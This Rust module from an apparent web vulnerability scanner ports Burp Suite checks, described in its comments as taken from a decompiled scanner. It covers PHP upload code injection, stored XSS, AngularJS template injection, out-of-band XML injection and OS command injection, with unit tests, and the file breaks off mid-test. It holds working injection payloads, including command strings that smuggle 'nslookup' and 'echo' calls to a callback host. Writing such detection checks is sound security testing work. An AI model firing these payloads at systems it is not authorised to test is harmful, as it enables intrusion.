//! Burp active-check families ported from the decompiled scanner (D-02):
//!
//! * PHP code injection, echo-based (burp.Zsn3 -> Zgeo.Zv -> Zi0f / Zpza ->
//!   Zxvv), on file-upload insertion points;
//! * Cross-site scripting (stored): Burp's XSS engine (burp.Zi6p.ZZ) run
//!   over an injection request and a later retrieval request;
//! * Client-side template injection (burp.Zrmh with Zmh4 / Zcle / Zg1t /
//!   Zr54 / Zgum);
//! * the out-of-band half of XML injection (burp.Zp7s -> Zsrh with the
//!   Ze_f schemaLocation and Zbiw XInclude payloads built by Zsdg).
//!
//! Every check is a pure function over send closures, so it is unit-testable
//! without network; scan.rs wires them into the per-insertion-point loop.
//! Burp's timing engine (burp.Zwj_) is in `scan::timing`; Zsn3's time-based
//! half runs as `CodeInjectionTime`.

use super::IpKind;
use webprobe_support::util;

fn rnd_from(alphabet: &[u8], n: usize) -> String {
    use rand::Rng;
    let mut g = rand::thread_rng();
    (0..n)
        .map(|_| alphabet[g.gen_range(0..alphabet.len())] as char)
        .collect()
}

/// Random lowercase letters (Burp's Zo1 random strings).
pub fn rnd_lower(n: usize) -> String {
    rnd_from(b"abcdefghijklmnopqrstuvwxyz", n)
}

/// burp.Zcub's alphabet; Burp's Collaborator-style ids use it too.
const ALNUM36: &str = "abcdefghijklmnopqrstuvwxyz0123456789";

/// Random lowercase letters and digits (Burp's `Zo1.ZK`, as in the
/// server-side JavaScript canaries `d98nm`, `st8j9`).
pub fn rnd_alnum(n: usize) -> String {
    rnd_from(ALNUM36.as_bytes(), n)
}

/// A random id in the a-z0-9 alphabet (the id Burp's Zie.ZS hands out when
/// no Collaborator rewrites it).
pub use webprobe_support::util::rnd_id;

fn body_of(resp: &[u8]) -> String {
    let p = util::parse_http(resp);
    String::from_utf8_lossy(&resp[p.head_len.min(resp.len())..]).into_owned()
}

fn contains(hay: &[u8], needle: &str) -> bool {
    !needle.is_empty() && hay.windows(needle.len()).any(|w| w == needle.as_bytes())
}

/// The Location target of a 3xx response.
pub fn redirect_location(resp: &[u8]) -> Option<String> {
    let p = util::parse_http(resp);
    let status: u16 = p
        .first
        .split_whitespace()
        .nth(1)
        .and_then(|s| s.parse().ok())?;
    if !(300..400).contains(&status) {
        return None;
    }
    util::get_header(&p.headers, "Location").filter(|l| !l.trim().is_empty())
}

// ============ PHP code injection, echo-based (burp.Zxvv) ============

/// burp.Zcub PHP_PAYLOAD_ONE / PHP_PAYLOAD_TWO shifts (Zcub.<clinit>:
/// `new Zcub(.., 4, 17)` and `(.., 5, 18)`).
pub const PHP_SHIFT_ONE: usize = 17;
pub const PHP_SHIFT_TWO: usize = 18;

/// burp.Zcub.Zy: each char of `token` moved `shift` places along a-z0-9.
/// A char outside the alphabet indexes as -1, as in Java's indexOf.
pub fn zcub_shift(token: &str, shift: usize) -> String {
    token
        .chars()
        .map(|c| {
            let i = ALNUM36.find(c).map(|i| i as i64).unwrap_or(-1);
            ALNUM36.as_bytes()[(i + shift as i64).rem_euclid(36) as usize] as char
        })
        .collect()
}

/// burp.Zg1y.Zr: the last 10 chars of the shifted token.
pub fn php_marker(token: &str, shift: usize) -> String {
    let s = zcub_shift(token, shift);
    s[s.len().saturating_sub(10)..].to_string()
}

/// burp.Zg1y.ZH: what an evaluating PHP interpreter prints, ONE + "42" + TWO
/// ("42" is Zg1y.a, decoded from Zg1y.<clinit>).
pub fn php_echo_expected(token: &str) -> String {
    format!(
        "{}42{}",
        php_marker(token, PHP_SHIFT_ONE),
        php_marker(token, PHP_SHIFT_TWO)
    )
}

/// burp.Zxvv.Zg (echo half only): `<?php printf("ONE".(7*6)."TWO");?>`.
#[cfg(test)]
pub fn php_echo_payload(token: &str) -> String {
    php_payload(token, None)
}

/// burp.Zxvv.Zg: the echo half and, with a Collaborator id, the
/// Collaborator half (Zxvv.ZQ) `gethostbyname("…");` before `?>`.
pub fn php_payload(token: &str, collaborator: Option<&str>) -> String {
    format!(
        "<?php printf(\"{}\".(7*6).\"{}\");{}?>",
        php_marker(token, PHP_SHIFT_ONE),
        php_marker(token, PHP_SHIFT_TWO),
        collaborator
            .map(|c| format!("gethostbyname(\"{c}\");"))
            .unwrap_or_default()
    )
}

/// burp.Zuxr.ZJ(".", "\"", id) for a DNS Collaborator: `id.` then the
/// Collaborator domain split in half by `"."`, so the name only exists once
/// PHP evaluates the concatenation (`x.oast"."fun` reads as `x.oast.fun`):
/// an echo of the uploaded file never resolves it. `dns_name` is the
/// payload host (`id.domain`). Burp's IP-only Collaborator variant
/// (fsockopen to the server address) does not apply to DNS payloads.
pub fn php_collaborator_host(id: &str, dns_name: &str) -> String {
    let domain = dns_name.strip_prefix(&format!("{id}.")).unwrap_or(dns_name);
    let half = (0..=domain.len() / 2)
        .rev()
        .find(|&i| domain.is_char_boundary(i))
        .unwrap_or(0);
    format!("{id}.{}\".\"{}", &domain[..half], &domain[half..])
}

/// burp.Ze2v.ZV via Zc3g.Zq: the uploaded file keeps its original name and
/// gains `token[2..12]` plus the ".php" extension (Zxvv's Zxvf type "php").
pub fn php_upload_filename(original: &str, token: &str) -> String {
    let tail = &token[2.min(token.len())..12.min(token.len())];
    format!("{original}{tail}.php")
}

pub struct PhpHit {
    pub filename: String,
    pub payload: String,
    pub expected: String,
    /// Index in the redirect chain where the evaluated output appeared (0 =
    /// the upload response itself).
    pub hop: usize,
}

/// Redirects followed after a file upload, like Burp's Zs31.ZW(true).
const PHP_MAX_REDIRECTS: usize = 5;

/// burp.Zsn3.Zw -> Ze2v.Zs -> Zxvv.Zt for one file-upload insertion point:
/// upload `<original><token[2..12]>.php` as text/plain with the printf
/// payload (`send(filename, content_type, content)`), then look for the
/// evaluated ONE42TWO in the response and along its redirect chain
/// (Zcgg.ZI -> Zd / ZF). The raw payload contains `"ONE".(7*6)."TWO"`, so an
/// echo of the upload never matches; only evaluation does.
pub fn run_php_echo_check<S, F>(
    original_filename: &str,
    token: &str,
    collaborator: Option<&str>,
    mut send: S,
    mut follow: F,
) -> Option<PhpHit>
where
    S: FnMut(&str, &str, &str) -> Option<Vec<u8>>,
    F: FnMut(&str) -> Option<Vec<u8>>,
{
    let filename = php_upload_filename(original_filename, token);
    let payload = php_payload(token, collaborator);
    let expected = php_echo_expected(token);
    let mut resp = send(&filename, "text/plain", &payload)?;
    for hop in 0..=PHP_MAX_REDIRECTS {
        if contains(&resp, &expected) {
            return Some(PhpHit {
                filename,
                payload,
                expected,
                hop,
            });
        }
        let loc = redirect_location(&resp)?;
        resp = follow(&loc)?;
    }
    None
}

// ============ Cross-site scripting (stored) (burp.Zi6p.ZZ) ============

pub struct StoredXssHit {
    pub payload: String,
    pub context: u8,
    /// Which retrieval request showed the stored payload.
    pub retrieval: usize,
    /// It came back in another letter case (`<SCRIPT>`).
    pub other_case: bool,
}

/// Stored XSS the way burp.Zi6p runs it in a stored context: the same
/// breakout engine as the reflected check (xss::run_xss_check), but each
/// attempt is "send the payload at the insertion point, then fetch the
/// retrieval request" and the retrieval response is what gets inspected.
/// A plain marker must first be found in one of the `retrievals` responses
/// (stored input, Burp's INPUT_RETRIEVAL_STORED pairing); only that
/// retrieval request is used for the breakout attempts.
/// `retrieve(i)` must only replay safe (GET) requests.
pub fn run_stored_xss_check<S, R>(
    value: &str,
    retrievals: usize,
    mut send: S,
    mut retrieve: R,
) -> Option<StoredXssHit>
where
    S: FnMut(&str) -> Option<Vec<u8>>,
    R: FnMut(usize) -> Option<Vec<u8>>,
{
    if retrievals == 0 {
        return None;
    }
    let marker = rnd_lower(10);
    send(&format!("{value}{marker}"))?;
    let shows = |r: Vec<u8>| contains(&r.to_ascii_lowercase(), &marker);
    let at = (0..retrievals).find(|&i| retrieve(i).is_some_and(shows))?;
    let hit = webprobe_xss::run_xss_check(value, |p| {
        send(p)?;
        retrieve(at)
    })?;
    Some(StoredXssHit {
        payload: hit.payload,
        context: hit.context,
        retrieval: at,
        other_case: hit.other_case,
    })
}

// ============ Client-side template injection (burp.Zrmh) ============

/// burp.Zrmh.Zi, decoded from Zrmh.<clinit>.
pub const CSTI_EXPR: &str = "{{a=(7*7.0)}}";

/// burp.Zcle.ZA: reflection contexts (xss::classify ids) the check accepts:
/// HTML text (19-22, and a textarea's 27) and every attribute value context
/// (4-15).
fn csti_context_ok(ctx: u8) -> bool {
    matches!(ctx, 4..=15 | 19..=22 | 27)
}

const VOID_ELEMENTS: [&str; 14] = [
    "area", "base", "br", "col", "embed", "hr", "img", "input", "link", "meta", "param", "source",
    "track", "wbr",
];

/// burp.Zg1t.ZW / ZY: the body ranges inside `ng-app` elements (from the end
/// of the ng-app start tag to the start of its end tag) and inside
/// `ng-non-bindable` elements. Like Zg1t, nesting is counted with a plain
/// start/end stack (names are not matched) and a scope that never closes is
/// not recorded. Comments, void elements and `/>` tags do not count, and
/// script/style contents are skipped.
type ScopeSpans = (Vec<(usize, usize)>, Vec<(usize, usize)>);

pub fn angular_scopes(body: &str) -> ScopeSpans {
    let lower = body.to_ascii_lowercase();
    let b = body.as_bytes();
    let mut scopes = Vec::new();
    let mut nonbind = Vec::new();
    // stacks of start-tag end offsets; the bottom entry is the scope element
    let mut app: Vec<usize> = Vec::new();
    let mut nb: Vec<usize> = Vec::new();
    let mut i = 0;
    while let Some(off) = body[i..].find('<') {
        let lt = i + off;
        if lower[lt..].starts_with("<!--") {
            i = lower[lt + 4..]
                .find("-->")
                .map(|e| lt + 4 + e + 3)
                .unwrap_or(b.len());
            continue;
        }
        let Some(gt_off) = body[lt..].find('>') else {
            break;
        };
        let gt = lt + gt_off;
        let inner = &lower[lt + 1..gt];
        i = gt + 1;
        if inner.starts_with('!') || inner.starts_with('?') {
            continue;
        }
        let closing = inner.starts_with('/');
        let name: String = inner
            .trim_start_matches('/')
            .chars()
            .take_while(|c| c.is_ascii_alphanumeric() || *c == '-')
            .collect();
        if name.is_empty() {
            continue;
        }
        if closing {
            for (stack, out) in [(&mut app, &mut scopes), (&mut nb, &mut nonbind)] {
                if let Some(start) = stack.pop()
                    && stack.is_empty()
                {
                    out.push((start, lt));
                }
            }
            continue;
        }
        if inner.trim_end().ends_with('/') || VOID_ELEMENTS.contains(&name.as_str()) {
            continue;
        }
        let has_attr = |attr: &str| {
            inner
                .split(|c: char| c.is_ascii_whitespace() || c == '/')
                .skip(1)
                .any(|a| a.split('=').next() == Some(attr))
        };
        // Zg1t: an element carrying the attribute always pushes; any other
        // start tag pushes only inside an open scope.
        for (stack, attr) in [(&mut app, "ng-app"), (&mut nb, "ng-non-bindable")] {
            if has_attr(attr) || !stack.is_empty() {
                stack.push(gt + 1);
            }
        }
        if name == "script" || name == "style" {
            let close = format!("</{name}");
            i = lower[i..].find(&close).map(|e| i + e).unwrap_or(b.len());
        }
    }
    (scopes, nonbind)
}

fn in_ranges(pos: usize, ranges: &[(usize, usize)]) -> bool {
    ranges.iter().any(|(s, e)| pos >= *s && pos <= *e)
}

/// Reflections of one marker looked at in a response: each is placed by
/// reading the page up to it.
const MAX_REFLECTIONS: usize = 100;

/// burp.Zcle.Zq: offsets of `marker` reflections that sit in an accepted
/// context inside an ng-app scope and outside any ng-non-bindable element.
fn scoped_reflections(body: &str, marker: &str) -> Vec<usize> {
    let (scopes, nonbind) = angular_scopes(body);
    if scopes.is_empty() {
        return Vec::new();
    }
    body.match_indices(marker)
        .map(|(p, _)| p)
        .take(MAX_REFLECTIONS)
        .filter(|&p| {
            in_ranges(p, &scopes)
                && !in_ranges(p, &nonbind)
                && csti_context_ok(webprobe_xss::classify(body, p))
        })
        .collect()
}

/// burp.Zr54.ZJ `(AngularJS v[0-9.]+)` (from the string map) over a script.
pub fn angular_version_in(script: &str) -> Option<String> {
    let mut from = 0;
    while let Some(i) = script[from..].find("AngularJS v") {
        let at = from + i;
        let rest = &script[at + 11..];
        let n = rest
            .find(|c: char| !(c.is_ascii_digit() || c == '.'))
            .unwrap_or(rest.len());
        if n > 0 {
            return Some(script[at..at + 11 + n].to_string());
        }
        from = at + 11;
    }
    None
}

/// The `src` of every `<script src=...>` start tag, in page order.
pub fn script_srcs(body: &str) -> Vec<String> {
    let lower = body.to_ascii_lowercase();
    let mut out = Vec::new();
    let mut from = 0;
    while let Some(i) = lower[from..].find("<script") {
        let at = from + i;
        let end = lower[at..].find('>').map(|e| at + e).unwrap_or(lower.len());
        let tag = &body[at..end];
        let tl = &lower[at..end];
        if let Some(s) = tl.find("src=") {
            let v = &tag[s + 4..];
            let src = match v.chars().next() {
                Some(q @ ('"' | '\'')) => v[1..].split(q).next().unwrap_or(""),
                _ => v
                    .split(|c: char| c.is_ascii_whitespace())
                    .next()
                    .unwrap_or(""),
            };
            if !src.trim().is_empty() {
                out.push(util::html_decode(src.trim()));
            }
        }
        from = end.max(at + 1);
    }
    out
}

pub struct CstiHit {
    pub payload: String,
    /// The HTML-decoded reflected span holding the template expression.
    pub reflection: String,
    /// "AngularJS vX.Y.Z" when a page script identified the framework
    /// (Zgum.Zk: Firm); None otherwise (Zgum.Zy: Tentative).
    pub angular_version: Option<String>,
}

impl CstiHit {
    pub fn confidence(&self) -> &'static str {
        if self.angular_version.is_some() {
            "Firm"
        } else {
            "Tentative"
        }
    }
}

/// burp.Zrmh.Zw: for each plain reflection type (replace, then append,
/// Zwe8.PLAIN_REFLECTION_TYPES), the plain marker must reflect in an
/// accepted context inside an ng-app scope (Zrmh.Z_); only then is
/// `m1{{a=(7*7.0)}}m2` sent (Zmh4.ZT). It is reported when, for a scoped
/// reflection of m1, the HTML-decoded span m1..m2 still contains the
/// expression (Zmh4.Zf): the template engine would evaluate it. Page
/// scripts are then fetched (`fetch_script(src)`) for an AngularJS version
/// banner (Zr54.ZK), which raises the confidence to Firm.
pub fn run_csti_check<S, F>(value: &str, mut send: S, mut fetch_script: F) -> Option<CstiHit>
where
    S: FnMut(&str) -> Option<Vec<u8>>,
    F: FnMut(&str) -> Option<Vec<u8>>,
{
    for append in [false, true] {
        let marker = rnd_lower(10);
        let plain = if append {
            format!("{value}{marker}")
        } else {
            marker.clone()
        };
        let Some(resp) = send(&plain) else { continue };
        if scoped_reflections(&body_of(&resp), &marker).is_empty() {
            continue;
        }
        let (m1, m2) = (rnd_lower(5), rnd_lower(5));
        let payload = format!("{m1}{CSTI_EXPR}{m2}");
        let probe = if append {
            format!("{value}{payload}")
        } else {
            payload
        };
        let Some(resp) = send(&probe) else { continue };
        let body = body_of(&resp);
        for pos in scoped_reflections(&body, &m1) {
            let Some(end) = body[pos..].find(&m2) else {
                continue;
            };
            let span = util::html_decode(&body[pos..pos + end + m2.len()]);
            if span.contains(CSTI_EXPR) {
                let angular_version = script_srcs(&body).iter().find_map(|src| {
                    fetch_script(src).and_then(|s| angular_version_in(&String::from_utf8_lossy(&s)))
                });
                return Some(CstiHit {
                    payload: probe,
                    reflection: span,
                    angular_version,
                });
            }
        }
    }
    None
}

// ============ XML injection, out-of-band half (burp.Zp7s -> Zsrh) ============

/// burp.Zp7s.Zh: the check skips HTTP header points (Zxmw.Zl lists HEADER
/// and the parameter-name kinds) and values that already hold '<' or '>'
/// (Zp7s.ZQ).
pub fn xml_oob_applies(kind: &IpKind, value: &str) -> bool {
    let type_ok = match kind {
        IpKind::Header | IpKind::ParamName(_) => false,
        IpKind::Query
        | IpKind::Body
        | IpKind::Json(_)
        | IpKind::GraphqlArg { .. }
        | IpKind::Multipart { .. }
        | IpKind::MultipartFilename { .. }
        | IpKind::Cookie
        | IpKind::PathFolder(_)
        | IpKind::PathFilename(_)
        | IpKind::EntireBody
        | IpKind::XmlParam { .. }
        | IpKind::XmlTag { .. }
        | IpKind::XmlAttr { .. }
        | IpKind::Base64 { .. }
        | IpKind::Extension(_) => true,
    };
    type_ok && !value.contains(['<', '>'])
}

/// burp.Ze_f.Zr wrapped by Zsdg.Zl for a value without markup: a random
/// three-letter root whose schemaLocation points at the Collaborator host.
pub fn xml_oob_xsd_payload(tag: &str, host: &str) -> String {
    format!(
        "<{tag} xmlns=\"http://a.b/\" xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xsi:schemaLocation=\"http://a.b/ http://{host}/{tag}.xsd\">{tag}</{tag}>"
    )
}

/// burp.Zbiw.ZK wrapped by Zsdg.Zu: an XInclude of the Collaborator host.
pub fn xml_oob_xinclude_payload(tag: &str, host: &str) -> String {
    format!(
        "<{tag} xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"http://{host}/foo\"/></{tag}>"
    )
}

/// burp.Zp7s.Zw, Collaborator half: send the schemaLocation payload, then
/// the XInclude payload (Zsrh over Ze_f, then over Zbiw), each replacing the
/// value. `xsd` / `xi` are (Collaborator id, host). Returns the (id, payload)
/// pairs sent; the caller registers each id so a later interaction raises
/// "XML injection" (Zh9s -> Zc3f -> Zs_g.XML_INJECTION -> Zuzl -> Zp9s.ZC:
/// medium severity, certain confidence).
pub fn run_xml_oob_check<S>(
    kind: &IpKind,
    value: &str,
    xsd: Option<(&str, &str)>,
    xi: Option<(&str, &str)>,
    mut send: S,
) -> Vec<(String, String)>
where
    S: FnMut(&str) -> Option<Vec<u8>>,
{
    let mut sent = Vec::new();
    if !xml_oob_applies(kind, value) {
        return sent;
    }
    let tag = rnd_lower(3);
    let probes = [
        xsd.map(|(id, host)| (id, xml_oob_xsd_payload(&tag, host))),
        xi.map(|(id, host)| (id, xml_oob_xinclude_payload(&tag, host))),
    ];
    for (id, payload) in probes.into_iter().flatten() {
        if send(&payload).is_some() {
            sent.push((id.to_string(), payload));
        }
    }
    sent
}

/// OS command injection, Collaborator half (burp.Zc99.Zu): `nslookup -q=cname`
/// payloads for the Collaborator domain, each with its own id. At normal and
/// thorough speed the replace payload (Ze2n mode 0, replaces the value), the
/// pipe and the ampersand payloads (mode 1, appended) run, then, as at fast
/// speed, the combined payload (Zwyn falls through from cases 1-2 to 3).
/// Returns (slot, payload with `%s`/`%1$s` = domain + ".", append?).
pub fn os_cmd_payloads(
    speed: crate::scan::ScanSpeed,
    mut domain_for: impl FnMut(&str) -> Option<String>,
) -> Vec<(&'static str, String, bool)> {
    const ALL: [(&str, &str, bool); 4] = [
        ("cmd0", "nslookup -q=cname %s&", false),
        ("cmd1", "|nslookup -q=cname %s&", true),
        ("cmd2", "'\"`0&nslookup -q=cname %s&`'", true),
        (
            "cmd3",
            "&nslookup -q=cname %s&'\\\"`0&nslookup -q=cname %1$s&`'",
            true,
        ),
    ];
    let from = if matches!(speed, crate::scan::ScanSpeed::Fast) {
        3
    } else {
        0
    };
    ALL[from..]
        .iter()
        .filter_map(|(slot, fmt, append)| {
            let d = format!("{}.", domain_for(slot)?);
            Some((*slot, fmt.replace("%1$s", &d).replace("%s", &d), *append))
        })
        .collect()
}

// ============ OS command injection, echo-based (burp.Zx8l.ZO) ============

/// One echo payload of burp.Zx8l (build 51467). `%%` in the template is
/// replaced by two random tokens with a space between them; `not_after` are
/// the byte strings that must not directly follow the tokens in the
/// response (the payload's own separator, also HTML-encoded: seeing it
/// there means the payload came back as text, not that `echo` ran). The
/// arrays are Zx8l's static fields Zw, Zm, ZH, ZZ and Za, read from the
/// loaded class.
pub struct OsCmdEcho {
    pub template: &'static str,
    not_after: &'static [&'static str],
}

const ECHO_PIPE: &[&str] = &["|", "&#124;", "&#x7c;", "&#X7c;"];
const ECHO_SEMICOLON: &[&str] = &[";", "&#59;", "&#x3b;", "&#X3b;"];
// Zx8l.Za as read from the loaded class by reflection (#757,
// qa/burp-captures-2026-12-09/reflection/EchoProbe.java): the bare line feed
// first, then `&#00;`, `&#x0a;` and `&#X0a;`. Zx8l.ZM rejects an occurrence
// when any entry follows the tokens, compared case-sensitively, so output
// that `echo` ends with "\n" is not reported for this payload; output ended
// by CRLF, or by nothing, still is.
const ECHO_NEWLINE: &[&str] = &["\n", "&#00;", "&#x0a;", "&#X0a;"];

/// Zx8l.ZN, Ze and Zn in order.
const OS_CMD_ECHO: [OsCmdEcho; 6] = [
    OsCmdEcho {
        template: "|echo %%||a #' |echo %%||a #|\" |echo %%||a #",
        not_after: ECHO_PIPE,
    },
    OsCmdEcho {
        template: "&echo %%&",
        not_after: &["&"],
    },
    OsCmdEcho {
        template: "\"|echo %% ||",
        not_after: ECHO_PIPE,
    },
    OsCmdEcho {
        template: "'|echo %% #xzwx",
        not_after: &["#"],
    },
    OsCmdEcho {
        template: ";echo %%;",
        not_after: ECHO_SEMICOLON,
    },
    OsCmdEcho {
        template: "\necho %%\n",
        not_after: ECHO_NEWLINE,
    },
];

/// The payloads Zx8l.ZO sends at a speed: the combined pipe payload always,
/// the ampersand and the two quoted pipe payloads from normal speed (Ze is
/// skipped below it), the semicolon and newline payloads only at thorough
/// speed (Zn). Each is appended to the value (Zc3d mode 1) and the first
/// one that shows its output ends the check.
pub fn os_cmd_echo_payloads(speed: crate::scan::ScanSpeed) -> &'static [OsCmdEcho] {
    use crate::scan::ScanSpeed;
    match speed {
        ScanSpeed::Fast => &OS_CMD_ECHO[..1],
        ScanSpeed::Normal => &OS_CMD_ECHO[..4],
        ScanSpeed::Thorough => &OS_CMD_ECHO[..],
    }
}

/// Zx8l.Zx's verdict on one response. `tokens` is what `echo` was asked to
/// print. An occurrence counts when the ten bytes before it do not contain
/// "echo" (else it is the payload reflected) and none of `not_after` follows
/// it. For the payload that ends in `xzwx`, any occurrence with `xzwx` soon
/// after it (Zx8l.ZM / ZC: within the tokens, " #", "xzwx" and ten more
/// bytes) rejects the whole response first: the payload was reflected with
/// its tail. Returns the offset of the echoed tokens.
pub fn os_cmd_echo_at(echo: &OsCmdEcho, resp: &[u8], tokens: &str) -> Option<usize> {
    let needle = tokens.as_bytes();
    if needle.is_empty() || resp.len() < needle.len() {
        return None;
    }
    let occurrences = || {
        resp.windows(needle.len())
            .enumerate()
            .filter(|(_, w)| *w == needle)
            .map(|(i, _)| i)
    };
    let lower = |bytes: &[u8]| String::from_utf8_lossy(bytes).to_ascii_lowercase();
    if echo.template.ends_with("xzwx") {
        let window = " #".len() + "xzwx".len() + needle.len() + 10;
        if occurrences().any(|at| lower(&resp[at..resp.len().min(at + window)]).contains("xzwx")) {
            return None;
        }
    }
    occurrences().find(|&at| {
        let after = &resp[at + needle.len()..];
        !lower(&resp[at.saturating_sub(10)..at]).contains("echo")
            && !echo
                .not_after
                .iter()
                .any(|p| after.starts_with(p.as_bytes()))
    })
}

pub struct OsCmdEchoHit {
    pub payload: String,
    /// What the response shows that only the command's output explains.
    pub tokens: String,
}

/// burp.Zx8l.ZO: send the echo payloads for `speed`, each appended to
/// `value`, until a response shows the tokens as output.
pub fn run_os_cmd_echo_check(
    speed: crate::scan::ScanSpeed,
    value: &str,
    mut send: impl FnMut(&str) -> Option<Vec<u8>>,
) -> Option<OsCmdEchoHit> {
    for echo in os_cmd_echo_payloads(speed) {
        let tokens = format!("{} {}", rnd_id(10), rnd_id(10));
        let payload = echo.template.replace("%%", &tokens);
        let Some(resp) = send(&format!("{value}{payload}")) else {
            continue;
        };
        if os_cmd_echo_at(echo, &resp, &tokens).is_some() {
            return Some(OsCmdEchoHit { payload, tokens });
        }
    }
    None
}

#[cfg(test)]
mod tests {
    /// The line-break payload (#757), with Burp's own separator list: output
    /// followed by a bare line feed is rejected as Burp rejects it; output
    /// ended by CRLF or by nothing is a hit; the payload reflected is not.
    #[test]
    fn os_cmd_echo_newline_payload_fires_on_real_output() {
        use super::*;
        use crate::scan::ScanSpeed;
        let page = |body: &str| {
            format!("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n\r\n{body}").into_bytes()
        };
        let newline = &OS_CMD_ECHO[5];
        assert_eq!(newline.template, "\necho %%\n");
        // Zx8l.Za lists the bare line feed, so this is not a hit in Burp.
        assert!(os_cmd_echo_at(newline, &page("PING x\naaa bbb\n"), "aaa bbb").is_none());
        // CRLF and no separator at all are.
        assert!(os_cmd_echo_at(newline, &page("aaa bbb\r\n"), "aaa bbb").is_some());
        assert!(os_cmd_echo_at(newline, &page("aaa bbb"), "aaa bbb").is_some());
        // The payload reflected, raw or with an encoded line feed, is not.
        assert!(os_cmd_echo_at(newline, &page("sent \necho aaa bbb\n"), "aaa bbb").is_none());
        assert!(os_cmd_echo_at(newline, &page("sent echo aaa bbb&#x0a;"), "aaa bbb").is_none());
        assert!(os_cmd_echo_at(newline, &page("aaa bbb&#x0a;"), "aaa bbb").is_none());
        // End to end at thorough speed: a shell behind the parameter that runs
        // only the line-break payload and ends lines with CRLF is reported with
        // that payload; one ending lines with a bare "\n" is not, as in Burp.
        let shell = |eol: &'static str| {
            move |v: &str| {
                let out = v.split("\necho ").nth(1).and_then(|r| r.split('\n').next());
                match out {
                    Some(tokens) => Some(page(&format!("ok{eol}{tokens}{eol}"))),
                    None => Some(page(&format!("unknown host {v}"))),
                }
            }
        };
        let hit =
            run_os_cmd_echo_check(ScanSpeed::Thorough, "127.0.0.1", shell("\r\n")).expect("fires");
        assert!(hit.payload.starts_with('\n') && hit.payload.contains(&hit.tokens));
        assert!(run_os_cmd_echo_check(ScanSpeed::Thorough, "127.0.0.1", shell("\n")).is_none());
    }

    /// burp.Zx8l.ZO: payloads per speed, and the verdict on a response.
    #[test]
    fn os_cmd_echo_follows_zx8l() {
        use super::*;
        use crate::scan::ScanSpeed;
        let count = |s| os_cmd_echo_payloads(s).len();
        assert_eq!(
            (
                count(ScanSpeed::Fast),
                count(ScanSpeed::Normal),
                count(ScanSpeed::Thorough)
            ),
            (1, 4, 6)
        );
        assert_eq!(
            OS_CMD_ECHO[0].template,
            "|echo %%||a #' |echo %%||a #|\" |echo %%||a #"
        );
        let page = |body: &str| {
            format!("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n\r\n{body}").into_bytes()
        };
        let (pipe, hash) = (&OS_CMD_ECHO[0], &OS_CMD_ECHO[3]);
        // The command ran: its output, nothing of the payload around it.
        assert!(os_cmd_echo_at(pipe, &page("PING 127.0.0.1\naaa bbb\n"), "aaa bbb").is_some());
        // The payload reflected: "echo" right before, or its separator right after.
        assert!(
            os_cmd_echo_at(
                pipe,
                &page("bad host: 127.0.0.1|echo aaa bbb||a #"),
                "aaa bbb"
            )
            .is_none()
        );
        assert!(os_cmd_echo_at(pipe, &page("you sent aaa bbb||a"), "aaa bbb").is_none());
        assert!(os_cmd_echo_at(pipe, &page("you sent aaa bbb&#x7c;&#x7c;a"), "aaa bbb").is_none());
        // One reflected and one printed occurrence: the printed one counts.
        assert!(os_cmd_echo_at(pipe, &page("|echo aaa bbb||a ... aaa bbb\n"), "aaa bbb").is_some());
        // The #xzwx payload: its tail anywhere soon after the tokens rejects the response.
        assert!(os_cmd_echo_at(hash, &page("aaa bbb\n"), "aaa bbb").is_some());
        assert!(os_cmd_echo_at(hash, &page("aaa bbb\nlater: aaa bbb #XZWX"), "aaa bbb").is_none());
        assert!(os_cmd_echo_at(pipe, &page("nothing"), "aaa bbb").is_none());

        // A shell behind the parameter: the appended payload's echo runs.
        let shell = |v: &str| {
            let out = v
                .split("|echo ")
                .nth(1)
                .and_then(|rest| rest.split("||").next())
                .map(str::to_string)?;
            Some(page(&format!("PING 127.0.0.1: 56 data bytes\n{out}\n")))
        };
        let hit = run_os_cmd_echo_check(ScanSpeed::Fast, "127.0.0.1", shell).expect("output shown");
        assert!(hit.payload.starts_with("|echo ") && hit.payload.contains(&hit.tokens));
        // An application that only repeats what it was given is not reported.
        let reflect = |v: &str| Some(page(&format!("unknown host {v}")));
        assert!(run_os_cmd_echo_check(ScanSpeed::Thorough, "127.0.0.1", reflect).is_none());
    }

    #[test]
    fn os_cmd_payloads_follow_zc99() {
        use crate::scan::ScanSpeed;
        let d = |slot: &str| Some(format!("{slot}.oob.invalid"));
        let normal = os_cmd_payloads(ScanSpeed::Normal, d);
        let got: Vec<(&str, &str, bool)> = normal
            .iter()
            .map(|(s, p, a)| (*s, p.as_str(), *a))
            .collect();
        assert_eq!(
            got,
            [
                ("cmd0", "nslookup -q=cname cmd0.oob.invalid.&", false),
                ("cmd1", "|nslookup -q=cname cmd1.oob.invalid.&", true),
                ("cmd2", "'\"`0&nslookup -q=cname cmd2.oob.invalid.&`'", true),
                (
                    "cmd3",
                    "&nslookup -q=cname cmd3.oob.invalid.&'\\\"`0&nslookup -q=cname cmd3.oob.invalid.&`'",
                    true
                ),
            ]
        );
        let fast = os_cmd_payloads(ScanSpeed::Fast, d);
        assert_eq!(fast.iter().map(|f| f.0).collect::<Vec<_>>(), ["cmd3"]);
        assert!(
            os_cmd_payloads(ScanSpeed::Thorough, |_| None).is_empty(),
            "no Collaborator, no probe"
        );
    }

    use super::*;
    use std::cell::RefCell;

    fn ok(body: &str) -> Option<Vec<u8>> {
        Some(format!("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n{body}").into_bytes())
    }

    /// A toy PHP interpreter for `printf("A".(7*6)."B");` inside `<?php ?>`.
    fn eval_php(src: &str) -> String {
        let Some(code) = src
            .strip_prefix("<?php ")
            .and_then(|s| s.strip_suffix("?>"))
        else {
            return src.to_string();
        };
        let Some(args) = code
            .strip_prefix("printf(")
            .and_then(|s| s.strip_suffix(");"))
        else {
            return src.to_string();
        };
        args.split('.')
            .map(|t| {
                if t == "(7*6)" {
                    "42".to_string()
                } else {
                    t.trim_matches('"').to_string()
                }
            })
            .collect()
    }

    #[test]
    fn php_markers_follow_zcub_and_zg1y() {
        assert_eq!(zcub_shift("abc", PHP_SHIFT_ONE), "rst");
        assert_eq!(zcub_shift("9", PHP_SHIFT_ONE), "q", "35+17 wraps to 16");
        assert_eq!(
            zcub_shift("-", PHP_SHIFT_TWO),
            "r",
            "a char outside a-z0-9 indexes as -1"
        );
        let token = "abcdefghijklmnopqrst";
        assert_eq!(
            php_marker(token, PHP_SHIFT_ONE),
            zcub_shift("klmnopqrst", PHP_SHIFT_ONE)
